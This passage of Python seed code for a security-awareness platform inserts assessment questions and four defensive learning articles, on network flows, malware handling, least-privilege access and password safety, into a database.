        assessment = Assessment(
            slug=data["slug"],
            title=data["title"],
            domain=data["domain"],
            difficulty=data["difficulty"],
            description=data["description"],
        )
        db.add(assessment)
        db.flush()
        for idx, q in enumerate(data["questions"]):
            options = [{"key": key, "text": text} for key, text in q["options"]]
            assessment.questions.append(AssessmentQuestion(
                position=idx,
                prompt=q["prompt"],
                options_json=json.dumps(options),
                correct_key=q["correct"],
                explanation=q["explanation"],
                points=1,
            ))
        created += 1
    return created


PLATFORM_RESOURCES = [
    {
        "title": "Network security fundamentals: flows, scans and brute force",
        "slug": "network-security-fundamentals",
        "category": "Network security",
        "body": (
            "A network flow summarises one connection attempt: how long it lasted, how many packets and bytes "
            "moved each way, and which service was contacted. Flow records are useful for detection because "
            "they reveal patterns without storing full packet contents.\n\n"
            "Common patterns:\n"
            "- Port scanning: one host makes many short connections to many ports in a short time.\n"
            "- Denial of service: a large volume of traffic to one service hides real users or exhausts resources.\n"
            "- Brute force: many failed login attempts to one service such as SSH or a web login.\n"
            "- Suspicious traffic: unusual volumes or destinations that do not match normal baselines.\n\n"
            "Cordon classifies uploaded flow datasets with a trained model. It does not capture live packets or block traffic. "
            "Always verify flagged flows against firewall, IDS and endpoint logs before acting."
        ),
    },
    {
        "title": "Malware, ransomware and safe handling of suspicious files",
        "slug": "malware-ransomware-safe-handling",
        "category": "Malware awareness",
        "body": (
            "Malware is software written to harm a system or its data. Ransomware encrypts files and demands payment "
            "to unlock them; other malware steals credentials, watches activity or uses the device in a botnet.\n\n"
            "Static warning signs include double file extensions such as invoice.html.exe, very high section entropy "
            "that suggests packing, unknown or unsigned binaries, and imports associated with downloading or injecting code. "
            "These are clues, not a confirmed verdict.\n\n"
            "Safe handling:\n"
            "- Never execute an untrusted file on your main machine.\n"
            "- Quarantine the file and report it to the security team.\n"
            "- After a ransomware alert: isolate affected devices and shares, do not pay, preserve evidence, and "
            "verify that backups are isolated and clean before restoring.\n\n"
            "Cordon's malware detector works from static features only and never executes files."
        ),
    },
    {
        "title": "Identity, access and least privilege",
        "slug": "identity-access-least-privilege",
        "category": "Identity and access",
        "body": (
            "Identity and access management (IAM) makes sure each person has the right access, for the right reason, "
            "for no longer than needed. Most account incidents come from shared logins, stale accounts and excessive roles.\n\n"
            "Practical habits:\n"
            "- Give every person a named account. Shared accounts remove accountability.\n"
            "- Apply least privilege: only the permissions the role needs.\n"
            "- Remove access immediately when a person leaves, and review roles on a schedule.\n"
            "- Enable multi-factor authentication on every important service.\n"
            "- Revoke sessions and tokens when someone signs out or resets a password.\n\n"
            "Verify your own access list from time to time and report accounts you do not recognise."
        ),
    },
    {
        "title": "Passwords, recovery and reset safety",
        "slug": "password-recovery-reset-safety",
        "category": "Password security",
        "body": (
            "Passwords are still the main way into most accounts, so the way they are stored, chosen and reset matters.\n\n"
            "Good practice:\n"
            "- Use a unique long passphrase for every service, kept in a password manager.\n"
            "- Never reuse a work password on personal sites.\n"
            "- Never commit passwords or keys to a repository. If a secret is exposed, rotate it immediately and "
            "remove it from history.\n"
            "- Enable multi-factor authentication so one leaked password is not enough.\n"
            "- Treat password reset links and codes as secrets: they are for you only and expire quickly.\n\n"
            "If someone asks you to request a reset and forward the link or code, it is a takeover attempt. Report it through the official support channel."
        ),
    },
]


def seed_platform_resources(db) -> int:
    from app.models import LearningResource

    created = 0
    for data in PLATFORM_RESOURCES:
        if db.query(LearningResource.id).filter(LearningResource.slug == data["slug"]).first():
            continue
        db.add(LearningResource(**data))
        created += 1
    return created
